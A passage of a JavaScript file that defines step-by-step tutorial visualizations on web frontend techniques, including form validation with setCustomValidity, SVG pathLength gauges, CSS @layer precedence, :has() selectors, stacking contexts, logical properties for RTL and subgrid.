                        { title: "User Types 'abc' & Blurs", items: [{ text: "minlength='8' -> validity.tooShort = true", cls: "is-out" }, { text: "validity.valid = false", cls: "is-out" }] },
                        { title: "Visual & ARIA State", items: [{ text: ":user-invalid matches -> red border", cls: "is-act" }, { text: "aria-invalid='true' + #err-msg", cls: "is-act" }] },
                    ]),
                    note: "Stage 2: After dirty blur (or submit attempt), <code>tooShort</code> fails and <code>:user-invalid</code> activates inline error feedback.",
                },
                {
                    stage: rowHTML("Submit While Invalid", [{ t: "form.checkValidity() === false -> preventDefault() + firstInvalid.focus()", c: "is-out" }]),
                    note: "Stage 3: Custom submit handler blocks network POST and moves keyboard focus directly to the first invalid control.",
                },
                {
                    stage: rowHTML("User Enters 'prod-eu-01'", [{ t: "tooShort=false, patternMismatch=false, customError=false -> valid=TRUE!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Native <code>ValidityState</code> + <code>:user-invalid</code> + server-side schema verification deliver accessible validation without heavy JS libraries.",
                },
            ]);
        },
    };

    VIZ["q21-custom-validity"] = {
        title: "Password Confirmation: Uncleared setCustomValidity Lockout vs Clean Reset",
        legend: [["lg-out", "stuck customError=true"], ["lg-done", "clears via setCustomValidity('')"]],
        options: [
            { value: "clean", label: "Optimal: setCustomValidity(pw === confirm ? '' : msg)" },
            { value: "stuck", label: "Baseline Bug: Missing setCustomValidity('') Reset" },
        ],
        build(opt = "clean") {
            if (opt === "stuck") {
                return trace([
                    {
                        stage: rowHTML("1. User Types Typo", [{ t: "pw='horse-99', confirm='wrong' -> setCustomValidity('Must match')", c: "is-out" }]),
                        note: "Step 1: Mismatch calls <code>setCustomValidity(\"Must match\")</code>, setting <code>validity.customError = true</code>.",
                    },
                    {
                        stage: rowHTML("2. User Fixes Typo!", [{ t: "pw='horse-99', confirm='horse-99' -> handler has NO else branch!", c: "is-out" }]),
                        note: "Step 2: User corrects <code>confirm</code> to match identically, but code forgot to call <code>setCustomValidity(\"\")</code>!",
                    },
                    {
                        stage: rowHTML("3. User Clicks Submit", [{ t: "validity.customError STILL true -> form.checkValidity() === FALSE forever!", c: "is-out" }]),
                        note: "Step 3: The form is permanently deadlocked — user cannot sign up even with matching passwords!",
                    },
                    {
                        stage: rowHTML("rule", [{ t: "Any non-empty string fails validation; ONLY empty string '' clears customError!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Every path through a custom validator MUST explicitly call <code>setCustomValidity(\"\")</code> when valid.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Mismatch Detected", [{ t: "confirm='wrong' -> setCustomValidity('Passwords must match.')", c: "is-act" }]),
                    note: "Step 1: While strings differ, <code>customError</code> marks the confirmation field invalid.",
                },
                {
                    stage: rowHTML("2. User Fixes Confirm", [{ t: "pw === confirm -> setCustomValidity('') called immediately on input!", c: "is-done" }]),
                    note: "Step 2: Passing empty string <code>\"\"</code> clears <code>validity.customError</code> to <code>false</code> instantaneously.",
                },
                {
                    stage: rowHTML("3. Autofill Contract", [{ t: "autocomplete='new-password' unlocks OS strong-password generator", c: "is-done" }]),
                    note: "Step 3: Semantic <code>autocomplete=\"new-password\"</code> lets password managers generate and save credentials cleanly.",
                },
                {
                    stage: rowHTML("4. Submit Succeeds", [{ t: "validity.valid === true -> account created cleanly!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Computing <code>const msg = match ? \"\" : \"...\"</code> and calling <code>setCustomValidity(msg)</code> unconditionally prevents lockout bugs.",
                },
            ]);
        },
    };

    VIZ["t22-svg-viewbox-dash"] = {
        title: "Inline SVG Coordinate Projection: viewBox='-50 -50 100 100' & pathLength='100'",
        legend: [["lg-act", "projecting coordinate"], ["lg-done", "normalized 0..100 stroke"]],
        build() {
            return trace([
                {
                    stage: layoutStageSVG(760, 140, "Outer CSS Viewport: 200x200px | Inner Camera: viewBox='-50 -50 100 100'", [
                        { x: 260, y: 30, w: 240, h: 92, label: "Origin (0, 0) Dead-Center -> Projects to (100px, 100px)!", state: "n-act" },
                    ]),
                    note: "Step 1: Centering <code>viewBox=\"-50 -50 100 100\"</code> places <code>(0, 0)</code> at the exact middle of the <code>200×200px</code> frame (`2×` scale).",
                },
                {
                    stage: rowHTML("Perimeter Normalization", [{ t: "<circle cx='0' cy='0' r='40' pathLength='100' />", c: "is-act" }]),
                    note: "Step 2: Instead of calculating <code>2 * π * 40 = 251.33</code> in JS, HTML <code>pathLength=\"100\"</code> normalizes circumference to <code>100</code> units!",
                },
                {
                    stage: rowHTML("CSS Dash Formula", [{ t: "stroke-dasharray: 100; stroke-dashoffset: calc(100 - var(--score))", c: "is-done" }]),
                    note: "Step 3: Setting <code>--score: 82</code> computes <code>stroke-dashoffset: 18</code>, sweeping exact <code>82%</code> of the circle from 12 o'clock!",
                },
                {
                    stage: rowHTML("Rotation & Theme", [{ t: "stroke='currentColor' + transform-box: fill-box; transform-origin: center", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Centered <code>viewBox</code>, <code>pathLength=\"100\"</code>, <code>currentColor</code>, and <code>transform-box: fill-box</code> power zero-JS vector gauges.",
                },
            ]);
        },
    };

    VIZ["q22-svg-pathlength"] = {
        title: "Pure-CSS SVG Gauge Sweep & Fixing Duplicate <defs> ID Collisions",
        legend: [["lg-out", "blank icon / mis-sized arc"], ["lg-done", "exact 82% sweep + unique defs"]],
        options: [
            { value: "clean", label: "Optimal: pathLength='100' + Unique / Non-display:none Defs" },
            { value: "bug", label: "Baseline: Guessed Dasharray + Hidden Duplicate id='a'" },
        ],
        build(opt = "clean") {
            if (opt === "bug") {
                return trace([
                    {
                        stage: rowHTML("Bug 1: Guessed Dasharray", [{ t: "stroke-dasharray: 240 on r=40 (251.33 actual) -> gap glitch at 100%!", c: "is-out" }]),
                        note: "Guessing pixel perimeter leaves an unintended notch or reaches 100% prematurely at 95% score.",
                    },
                    {
                        stage: rowHTML("Bug 2: Hidden Drawer SVG", [{ t: "<div style='display:none'><svg><linearGradient id='a'>...</svg></div>", c: "is-out" }]),
                        note: "A collapsed mobile drawer earlier in the DOM defines generic <code>&lt;linearGradient id=\"a\"&gt;</code> inside <code>display: none</code>.",
                    },
                    {
                        stage: rowHTML("Header Icon Resolves url(#a)", [{ t: "Matches FIRST #a in document (inside display:none!) -> RENDERS BLANK!", c: "is-out" }]),
                        note: "Because inline SVG IDs are document-global, the visible desktop header icon points to the dead hidden gradient!",
                    },
                    {
                        stage: rowHTML("verdict", [{ t: "Never put shared SVG <defs> inside display:none or leave generic id='a'", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Prefix inline SVG <code>&lt;defs&gt;</code> IDs uniquely and normalize curved strokes with <code>pathLength=\"100\"</code>.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Shared 0x0 Sprite", [{ t: "<svg width='0' height='0' style='position:absolute'> (NOT display:none!)", c: "is-done" }]),
                    note: "Step 1: Host shared gradients (<code>#tt-brand-grad</code>) in a <code>0×0</code> positioned SVG so <code>url(#tt-brand-grad)</code> always paints.",
                },
                {
                    stage: cellsHTML(["--score: 0 (offset 100)", "--score: 40 (offset 60)", "--score: 82 (offset 18)", "--score: 100 (offset 0)"], { 2: "is-done" }, { 2: "82% exact!" }),
                    note: "Step 2: <code>pathLength=\"100\"</code> maps <code>--score: 0..100</code> linearly to <code>stroke-dashoffset: 100..0</code> on any path or circle.",
                },
                {
                    stage: rowHTML("3. 12-o'clock Origin", [{ t: "viewBox='-50 -50 100 100' + .gauge-arc { transform: rotate(-90deg) }", c: "is-done" }]),
                    note: "Step 3: Rotating <code>-90deg</code> around centered <code>(0, 0)</code> starts the progress sweep cleanly at the top.",
                },
                {
                    stage: rowHTML("4. Accessible Role", [{ t: "<svg role='img' aria-label='Service health score: 82%'>", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Zero JavaScript geometry calls, zero duplicate-ID blackouts, and clean screen-reader announcements.",
                },
            ]);
        },
    };

    VIZ["t23-cascade-layers"] = {
        title: "@layer Precedence Ladder & The !important Inversion Rule",
        legend: [["lg-done", "winning declaration"], ["lg-out", "overridden layer"], ["lg-cmp", "!important inverted winner"]],
        options: [
            { value: "normal", label: "Normal Rules: Later Layer Beats Higher Specificity" },
            { value: "important", label: "!important Rules: EARLIER Layer Wins (Inversion!)" },
        ],
        build(opt = "normal") {
            const order = ["@layer reset", "@layer vendor", "@layer components", "@layer utilities", "Unlayered CSS"];
            if (opt === "important") {
                return trace([
                    {
                        stage: cellsHTML(order, { 0: "is-active", 3: "is-active" }, { 0: "!important", 3: "!important" }),
                        note: "Scenario: Both <code>@layer reset</code> (earliest) and <code>@layer utilities</code> (later) declare <code>!important</code> on <code>display</code>.",
                    },
                    {
                        stage: rowHTML("Spec Inversion Rule", [{ t: "!important INVERTS layer precedence (just like User !important > Author !important)!", c: "is-cmp" }]),
                        note: "Why? So foundational safety/a11y guards in early layers (<code>[hidden] { display: none !important }</code>) cannot be broken accidentally!",
                    },
                    {
                        stage: cellsHTML(order, { 0: "is-done", 1: "is-dim", 2: "is-dim", 3: "is-out", 4: "is-out" }, { 0: "HIGHEST !imp", 3: "loses", 4: "LOWEST !imp" }),
                        note: "Under <code>!important</code>, <code>@layer reset !important</code> beats <code>@layer utilities !important</code> AND unlayered <code>!important</code>!",
                    },
                    {
                        stage: rowHTML("takeaway", [{ t: "Keep !important out of utilities; reserve early-layer !important for [hidden] guards", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Normal styles climb UP the layer list (`utilities` > `reset`); `!important` styles invert and climb DOWN (`reset !important` > `utilities !important`).",
                    },
                ]);
            }
            return trace([
                {
                    stage: cellsHTML(order, { 0: "is-dim", 1: "is-active", 2: "is-dim", 3: "is-active", 4: "is-cmp" }, { 1: "(1, 3, 2)", 3: "(0, 1, 0)", 4: "watch out!" }),
                    note: "Line 1 contract: <code>@layer reset, vendor, components, utilities;</code>. Notice <b>Unlayered CSS</b> sits ABOVE all named layers!",
                },
                {
                    stage: panesHTML([
                        { title: "@layer vendor (priority 2)", items: [{ text: "#dp table.grid td.today -> specificity (1, 3, 2)", cls: "is-out" }] },
                        { title: "@layer utilities (priority 4)", items: [{ text: ".bg-brand -> specificity (0, 1, 0) WINS!", cls: "is-done" }] },
                    ]),
                    note: "Cascade compares <b>Layer Precedence BEFORE Specificity</b>: <code>utilities (0, 1, 0)</code> beats <code>vendor (1, 3, 2)</code> effortlessly!",
                },
                {
                    stage: rowHTML("Unlayered Trap Check", [{ t: "Wrap reset.css inside @layer reset — unlayered p { margin:0 } would beat @layer utilities!", c: "is-cmp" }]),
                    note: "If a legacy reset stylesheet is left outside <code>@layer</code>, its unlayered rules overpower every normal layered utility!",
                },
                {
                    stage: rowHTML("Donut @scope Bonus", [{ t: "@scope (.prose) to (.demo-stage) -> stops prose bleed + breaks ties by DOM proximity", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Declare your full <code>@layer</code> stack on line 1, import third-party CSS into <code>layer(vendor)</code>, and keep zero accidental unlayered resets.",
                },
            ]);
        },
    };

    VIZ["q23-layer-architecture"] = {
        title: "Taming Third-Party Vendor Specificity (1, 3, 2) With @layer",
        legend: [["lg-out", "vendor ID wins / !important debt"], ["lg-done", "(0,1,0) component wins cleanly"]],
        options: [
            { value: "layered", label: "Optimal: @layer reset, vendor, components, utilities" },
            { value: "unlayered", label: "Baseline: Flat Unlayered CSS Clash" },
        ],
        build(opt = "layered") {
            if (opt === "unlayered") {
                return trace([
                    {
                        stage: rowHTML("Vendor Rule", [{ t: "#dp-root table.dp-grid td.dp-cell.is-today { background: #ff0055 } -> (1, 3, 2)", c: "is-act" }]),
                        note: "Third-party calendar ships an ID-rooted descendant chain with specificity <code>(1, 3, 2)</code>.",
                    },
                    {
                        stage: rowHTML("Design System Class", [{ t: ".dp-today-brand { background: #2dd4bf } -> (0, 1, 0) LOSES!", c: "is-out" }]),
                        note: "In flat unlayered CSS, your clean single-class override loses regardless of file import order.",
                    },
                    {
                        stage: rowHTML("Ugly Workaround", [{ t: "#dp-root .dp-today-brand { background: #2dd4bf !important }", c: "is-out" }]),
                        note: "Team couples code to vendor internal IDs and escalates to <code>!important</code>.",
                    },
                    {
                        stage: rowHTML("verdict", [{ t: "Specificity shouldn't dictate architectural ownership across vendor boundaries", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Without <code>@layer</code>, third-party selector bloat pollutes your own stylesheet specificity.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Layer Order Header", [{ t: "@layer reset, vendor, components, utilities;", c: "is-act" }]),
                    note: "Step 1: Lock global architectural layer precedence at the top of your entry stylesheet.",
                },
                {
                    stage: rowHTML("2. Sandbox Vendor CSS", [{ t: "@import url('datepicker.css') layer(vendor); -> traps (1, 3, 2) inside vendor!", c: "is-done" }]),
                    note: "Step 2: Pulling third-party CSS into <code>layer(vendor)</code> isolates all its IDs inside priority tier 2.",
                },
                {
                    stage: rowHTML("3. Clean Override", [{ t: "@layer components { .dp-today-brand { background: #2dd4bf } } -> (0, 1, 0) WINS!", c: "is-done" }]),
                    note: "Step 3: Because <code>components &gt; vendor</code>, specificity <code>(0, 1, 0)</code> wins without even looking at <code>(1, 3, 2)</code>!",
                },
                {
                    stage: rowHTML("Verified", [{ t: "Computed background = #2dd4bf (0 IDs, 0 !important)", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>@layer</code> separates architectural ownership from selector complexity.",
                },
            ]);
        },
    };

    VIZ["t24-has-relational"] = {
        title: "Relational :has() Queries & Pre-Filtered :nth-child(even of :not([hidden]))",
        legend: [["lg-done", "matched & adapted"], ["lg-out", "filtered hidden row"], ["lg-act", "querying subtree"]],
        build() {
            return trace([
                {
                    stage: layoutStageSVG(760, 126, "1. Parent Structural Query: .card:has(> figure) Upgrades 1-Col -> 2-Col Split!", [
                        { x: 40, y: 36, w: 320, h: 66, label: ".card (no figure -> 1-col block)", state: "n-idle" },
                        { x: 390, y: 36, w: 120, h: 66, label: "<figure>", state: "n-act" },
                        { x: 518, y: 36, w: 202, h: 66, label: ".card:has(> figure) -> 2-col!", state: "n-done" },
                    ]),
                    note: "<code>.card:has(&gt; figure)</code> inspects direct children and switches layout to a 2-column Grid with zero prop-drilled modifier classes.",
                },
                {
                    stage: rowHTML("2. Previous-Sibling Query", [{ t: "h2:has(+ .eyebrow-sub) { margin-block-end: 0.25rem }", c: "is-done" }]),
                    note: "<code>h2:has(+ .eyebrow-sub)</code> selects <code>&lt;h2&gt;</code> right <em>before</em> a subtitle — previously impossible in CSS!",
                },
                {
                    stage: cellsHTML(
                        ["r1 (vis #1)", "r2 [hidden]", "r3 (vis #2 -> STRIPED!)", "r4 (vis #3)", "r5 (vis #4 -> STRIPED!)"],
                        { 0: "is-dim", 1: "is-out", 2: "is-done", 3: "is-dim", 4: "is-done" },
                        { 1: "skipped", 2: "even #2", 4: "even #4" }
                    ),
                    note: "<code>tr:nth-child(even of :not([hidden]))</code> filters out <code>[hidden]</code> Row 2 first, keeping zebra stripes alternating on visible rows <code>r3</code> and <code>r5</code>!",
                },
                {
                    stage: rowHTML("3. Parent State Query", [{ t: ".form-row:has(input:user-invalid) -> highlights wrapper & label in 0 JS!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Anchor <code>:has(&gt; ...)</code> to component classes and use <code>:nth-child(An+B of selector)</code> for filter-resilient lists.",
                },
            ]);
        },
    };

    VIZ["q24-has-adaptive-card"] = {
        title: "Self-Adapting Card & Form Field: Prop-Drilling vs :has() Queries",
        legend: [["lg-out", "extra classes / broken stripes"], ["lg-done", "zero-class :has() adaptation"]],
        options: [
            { value: "has", label: "Optimal: :has(> figure) + :has(+ .sub) + :has(:user-invalid)" },
            { value: "props", label: "Baseline: Manual Modifier Classes & JS Listeners" },
        ],
        build(opt = "has") {
            if (opt === "props") {
                return trace([
                    {
                        stage: rowHTML("Template Burden", [{ t: "Must pass .card--has-figure & .h2--has-sub flags through 4 component layers", c: "is-out" }]),
                        note: "Every caller must synchronize boolean layout classes with optional children.",
                    },
                    {
                        stage: rowHTML("CMS Slot Mismatch", [{ t: "Optional <figure> returns empty -> card stuck in 2-col with 200px blank hole!", c: "is-out" }]),
                        note: "If an image slot renders empty while <code>.card--has-figure</code> stays true, a <code>200px</code> empty column remains.",
                    },
                    {
                        stage: rowHTML("JS Invalid Sync", [{ t: "Requires blur/input/invalid JS listeners just to color parent <label> red", c: "is-out" }]),
                        note: "Parent form-field highlighting required imperative DOM class toggling.",
                    },
                    {
                        stage: rowHTML("verdict", [{ t: "Duplicated truth between DOM structure and modifier class strings", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Let CSS query actual child presence directly instead of duplicating state in class strings.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Media Presence", [{ t: ".feature-card:has(> figure) -> 200px minmax(0, 1fr) ONLY when <figure> exists", c: "is-done" }]),
                    note: "Step 1: Omitting <code>&lt;figure&gt;</code> automatically collapses the card back to a full-width single column.",
                },
                {
                    stage: rowHTML("2. Heading + Subtitle", [{ t: ".feature-card h2:has(+ .eyebrow-sub) -> tightens margin from 16px to 4px", c: "is-done" }]),
                    note: "Step 2: <code>&lt;h2&gt;</code> tightens spacing only when an adjacent <code>.eyebrow-sub</code> actually follows it.",
                },
                {
                    stage: rowHTML("3. Validation Escalation", [{ t: ".form-row:has(input:user-invalid) label { color: #f48771 }", c: "is-done" }]),
                    note: "Step 3: Parent label and border react live to descendant <code>:user-invalid</code> state with zero JavaScript.",
                },
                {
                    stage: rowHTML("Result", [{ t: "0 prop-drilled modifier classes + 0 JS state listeners", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Scoped direct-child and sibling <code>:has()</code> queries keep HTML templates lean and self-healing.",
                },
            ]);
        },
    };

    VIZ["t25-stacking-contexts"] = {
        title: "Why z-index: 99999 Loses to z-index: 1 Across Sibling Stacking Contexts",
        legend: [["lg-out", "trapped inside z=0 folder"], ["lg-done", "paints on top (z=1 folder)"], ["lg-act", "comparing root context"]],
        build() {
            const W = 800, H = 220;
            const nodes = {
                root: { x: 290, y: 12, w: 220, h: 38, label: "Root <html> Context" },
                cardA: { x: 60, y: 86, w: 290, h: 44, label: ".card-a (transform: translateY(0))", sub: "Creates Stacking Context [0]!" },
                tip: { x: 85, y: 164, w: 240, h: 40, label: ".tooltip (z-index: 99999)", sub: "Path = [0, 99999]" },
                cardB: { x: 450, y: 86, w: 290, h: 44, label: ".card-b (position:relative; z-index:1)", sub: "Path = [1] -> PAINTS OVER .tooltip!" },
            };
            const edges = [{ a: "root", b: "cardA" }, { a: "cardA", b: "tip" }, { a: "root", b: "cardB" }];
            return trace([
                {
                    stage: scene(W, H, nodes, edges, { n: { root: "n-act", cardA: "n-act" }, e: { "root>cardA": "e-act" } }),
                    note: "Step 1: <code>.card-a</code> has a residual <code>transform: translateY(0)</code> (or <code>opacity: 0.99</code>), silently creating a Stacking Context at level <code>0</code>!",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { root: "n-done", cardA: "n-out", tip: "n-out" }, e: { "cardA>tip": "e-act" } }),
                    note: "Step 2: <code>.tooltip</code> sets <code>z-index: 99999</code>, which ONLY orders it inside <code>.card-a</code> (flattened to <code>[0, 99999]</code> before leaving <code>.card-a</code>!).",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { root: "n-done", cardA: "n-out", tip: "n-out", cardB: "n-done" }, e: { "root>cardB": "e-done" } }),
                    note: "Step 3: At the root context, <code>.card-b</code> (<code>[1]</code>) compares against <code>.card-a</code> (<code>[0]</code>): <code>1 &gt; 0</code>, so <code>.card-b</code> covers <code>.tooltip</code>!",
                },
                {
                    stage: rowHTML("2 Clean Escapes", [
                        { t: "1. Remove lingering transform (end keyframes at transform: none)", c: "is-done" },
                        { t: "2. Or promote overlay to Top Layer ([popover] / <dialog>)", c: "is-done" },
                    ]),
                    note: "<b>Conclusion.</b> <code>z-index</code> never escapes its parent Stacking Context; audit unexpected <code>transform</code>/<code>opacity</code> ancestors or use Top Layer.",
                },
            ]);
        },
    };

    VIZ["q25-isolation-stacking"] = {
        title: "Containing z-index: -1 Flourishes With isolation: isolate",
        legend: [["lg-out", "sinks behind dark panel!"], ["lg-done", "sealed between panel & text"]],
        options: [
            { value: "isolated", label: "Optimal: .highlight { isolation: isolate }" },
            { value: "sunk", label: "Baseline: Unisolated ::before { z-index: -1 }" },
        ],
        build(opt = "isolated") {
            if (opt === "sunk") {
                return trace([
                    {
                        stage: rowHTML("Paint Stack Setup", [{ t: "Root -> .feature-panel (bg: #11151a, NO stacking context) -> h2 -> ::before (z:-1)", c: "is-act" }]),
                        note: "Neither <code>.feature-panel</code> nor <code>h2</code> establishes a Stacking Context.",
                    },
                    {
                        stage: cellsHTML(["1. Root bg", "2. ::before (z-index: -1)!", "3. .feature-panel #11151a bg!", "4. h2 text"], { 1: "is-out", 2: "is-active" }, { 1: "HIDDEN!", 2: "covers #2!" }),
                        note: "In the 7-step paint order, negative <code>z-index: -1</code> sinks to Step 2 of the root context — <b>behind</b> <code>.feature-panel</code>'s Step 3 background!",
                    },
                    {
                        stage: rowHTML("Visual Bug", [{ t: "Teal highlight bar disappears completely behind #11151a card!", c: "is-out" }]),
                        note: "Developers often respond by littering magic <code>z-index: 1</code> and <code>z-index: 2</code> numbers across panels.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Add isolation: isolate directly on h2.highlight-clean", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Unisolated negative <code>z-index</code> children fall all the way to the nearest ancestor Stacking Context's floor.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Seal Local Floor", [{ t: "h2.highlight-clean { position: relative; isolation: isolate }", c: "is-act" }]),
                    note: "Step 1: <code>isolation: isolate</code> creates a dedicated local Stacking Context on <code>&lt;h2&gt;</code> with zero magic <code>z-index</code> numbers.",
                },
                {
                    stage: cellsHTML(["1. .feature-panel #11151a bg", "2. [h2 floor] ::before (z:-1)", "3. [h2 inline] heading glyphs"], { 0: "is-dim", 1: "is-done", 2: "is-done" }, { 1: "SEALED!", 2: "on top" }),
                    note: "Step 2: Now <code>::before { z-index: -1 }</code> stops at <code>&lt;h2&gt;</code>'s floor — directly above <code>#11151a</code> and directly behind the heading letters!",
                },
                {
                    stage: rowHTML("3. Zero Side Effects", [{ t: "Doesn't hijack position:fixed or invent competing z-index tiers", c: "is-done" }]),
                    note: "Step 3: Neighboring dropdowns and sibling cards remain completely unaffected.",
                },
                {
                    stage: rowHTML("Verified", [{ t: "Crisp teal bar behind heading text on any opaque card surface", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>isolation: isolate</code> is the cleanest, zero-side-effect tool for sealing negative <code>z-index</code> pseudo-elements and blend modes.",
                },
            ]);
        },
    };

    VIZ["t26-intrinsic-logical"] = {
        title: "Intrinsic Sizing: min-content (90px) vs max-content (420px) vs fit-content",
        legend: [["lg-cmp", "min-content / max-content bound"], ["lg-done", "fit-content resolved width"], ["lg-out", "overflow"]],
        build() {
            return trace([
                {
                    stage: layoutStageSVG(760, 130, "600px Container | Phrase min-content = 90px, max-content = 420px", [
                        { x: 40, y: 38, w: 96, h: 32, label: "min-c (90)", state: "n-cmp" },
                        { x: 150, y: 38, w: 380, h: 32, label: "fit-content = 420px (shrink-wraps 1 line!)", state: "n-done" },
                    ]),
                    note: "At <code>600px</code> available space: <code>fit-content</code> = <code>min(420, max(90, 600)) = 420px</code> (hugs short phrase without stretching to 600px!).",
                },
                {
                    stage: layoutStageSVG(760, 130, "260px Narrow Mobile Container: max-content Overflows, fit-content Wraps!", [
                        { x: 40, y: 34, w: 260, h: 32, label: "fit-content = 260px (wraps onto 2 lines!)", state: "n-done" },
                        { x: 40, y: 74, w: 420, h: 30, label: "max-content = 420px (+160px OVERFLOW!)", state: "n-out" },
                    ]),
                    note: "At <code>260px</code> available space: <code>fit-content</code> = <code>min(420, max(90, 260)) = 260px</code> — wrapping safely where <code>max-content</code> overflows!",
                },
                {
                    stage: rowHTML("60px Micro Slot", [{ t: "min(420, max(90, 60)) = 90px -> stops cleanly at longest-word min-content floor", c: "is-cmp" }]),
                    note: "Below <code>90px</code>, <code>fit-content</code> stops at <code>min-content (90px)</code> unless <code>overflow-wrap: break-word</code> breaks long tokens.",
                },
                {
                    stage: rowHTML("Flow-Relative Axes", [{ t: "inline-size + margin-inline-start + border-inline-start -> auto-flips in RTL!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>fit-content</code> combines shrink-wrapping with responsive line wrapping, and logical properties internationalize layouts automatically.",
                },
            ]);
        },
    };

    VIZ["q26-logical-rtl"] = {
        title: "LTR / RTL Callout & CTA Bar: Physical left/right vs Flow-Relative Logical CSS",
        legend: [["lg-out", "backwards in Arabic RTL"], ["lg-done", "flips automatically for LTR & RTL"]],
        options: [
            { value: "logical", label: "Optimal: border-inline-start + margin-inline-start + :dir(rtl)" },
            { value: "physical", label: "Baseline: border-left + margin-left: auto" },
        ],
        build(opt = "logical") {
            if (opt === "physical") {
                return trace([
                    {
                        stage: layoutStageSVG(760, 124, "English <html dir='ltr'>: Physical border-left & margin-left: auto Look OK", [
                            { x: 40, y: 38, w: 12, h: 52, label: "|", state: "n-done" },
                            { x: 60, y: 38, w: 380, h: 52, label: "Text starts on left...", state: "n-idle" },
                            { x: 580, y: 38, w: 140, h: 52, label: "Continue ->", state: "n-done" },
                        ]),
                        note: "In English LTR, physical <code>left</code> happens to coincide with <code>inline-start</code>.",
                    },
                    {
                        stage: layoutStageSVG(760, 124, "Arabic <html dir='rtl'>: Accent Stuck on Trailing Left + Arrow Points Backward!", [
                            { x: 40, y: 38, w: 12, h: 52, label: "|", state: "n-out" },
                            { x: 60, y: 38, w: 140, h: 52, label: "Continue ->", state: "n-out" },
                            { x: 340, y: 38, w: 380, h: 52, label: "...Arabic text starts on RIGHT (no accent!)", state: "n-out" },
                        ]),
                        note: "In Arabic RTL, <code>border-left</code> stays stuck on the trailing left edge and <code>→</code> points backward against reading flow!",
                    },
                    {
                        stage: rowHTML("Maintenance Burden", [{ t: "Forces writing duplicate [dir='rtl'] override rules for every component!", c: "is-out" }]),
                        note: "Physical directions double your directional CSS maintenance surface.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Author flow-relative inline-start / inline-end from day one", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Replace physical <code>left</code>/<code>right</code> layout rules with logical <code>inline-start</code>/<code>inline-end</code>.",
                    },
                ]);
            }
            return trace([
                {
                    stage: layoutStageSVG(760, 124, "1. <html dir='ltr'>: inline-start = Left | inline-end = Right", [
                        { x: 40, y: 38, w: 12, h: 52, label: "|", state: "n-done" },
                        { x: 60, y: 38, w: 380, h: 52, label: "Encrypted traffic (text-align: start)", state: "n-done" },
                        { x: 580, y: 38, w: 140, h: 52, label: "Continue ->", state: "n-done" },
                    ]),
                    note: "In LTR, <code>border-inline-start</code> draws on the left and <code>margin-inline-start: auto</code> pushes the button right.",
                },
                {
                    stage: layoutStageSVG(760, 124, "2. <html dir='rtl'>: SAME CSS Auto-Mirrors Border, Alignment & CTA!", [
                        { x: 40, y: 38, w: 140, h: 52, label: "<- Continue", state: "n-done" },
                        { x: 320, y: 38, w: 380, h: 52, label: "Arabic prose aligned right (inline-start)", state: "n-done" },
                        { x: 708, y: 38, w: 12, h: 52, label: "|", state: "n-done" },
                    ]),
                    note: "Flipping <code>dir=\"rtl\"</code> moves <code>border-inline-start</code> to the right, pushes CTA left, and aligns text right automatically!",
                },
                {
                    stage: rowHTML("3. Directional Icon", [{ t: ".icon-next:dir(rtl) { transform: scaleX(-1) } mirrors '->' to '<-'", c: "is-done" }]),
                    note: "<code>:dir(rtl)</code> mirrors directional arrows while non-directional icons (magnifying glass, checkmark) stay unflipped.",
                },
                {
                    stage: rowHTML("Verified", [{ t: "1 stylesheet supports English LTR, Arabic/Hebrew RTL, and vertical modes", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Logical properties plus <code>:dir(rtl)</code> icon mirroring give effortless bi-directional support.",
                },
            ]);
        },
    };

    VIZ["t27-subgrid-breakout"] = {
        title: "CSS subgrid Cross-Card Row Alignment & Named-Line Breakout Tracks",
        legend: [["lg-done", "laser-aligned shared subgrid track"], ["lg-act", "tallest content sets row height"]],
        build() {
            return trace([
                {
                    stage: layoutStageSVG(760, 162, "Row 1 (Headers): Card 2 Wraps to 58px -> Lifts All 3 Headers to 58px!", [
                        { x: 36, y: 34, w: 216, h: 44, label: "Pro (58px shared row 1)", state: "n-done" },
                        { x: 272, y: 34, w: 216, h: 44, label: "Enterprise Multi-Region (58px)", state: "n-act" },
                        { x: 508, y: 34, w: 216, h: 44, label: "Custom (58px shared row 1)", state: "n-done" },
                    ]),
                    note: "Step 1: With <code>grid-row: span 3; grid-template-rows: subgrid;</code>, Card 2's 2-line title expands shared Row 1 across all three cards!",
                },
                {
                    stage: layoutStageSVG(760, 162, "Row 2 (Bodies): Card 3's 112px Body Aligns All 3 Descriptions & Dividers!", [
                        { x: 36, y: 84, w: 216, h: 58, label: "Body 1 (112px shared row 2)", state: "n-done" },
                        { x: 272, y: 84, w: 216, h: 58, label: "Body 2 (112px shared row 2)", state: "n-done" },
                        { x: 508, y: 84, w: 216, h: 58, label: "Long Body 3 (sets 112px!)", state: "n-act" },
                    ]),
                    note: "Step 2: Every card's body starts at the exact same Y-coordinate (`y = 58px`) and stretches cleanly to `112px`.",
                },
                {
                    stage: rowHTML("Row 3 (Footers)", [{ t: "$49/mo | $299/mo | Contact Sales -> locked on identical baseline (44px)", c: "is-done" }]),
                    note: "Step 3: Price footers align on a shared horizontal track while each <code>&lt;article&gt;</code> keeps its semantic DOM wrapper intact!",
                },
                {
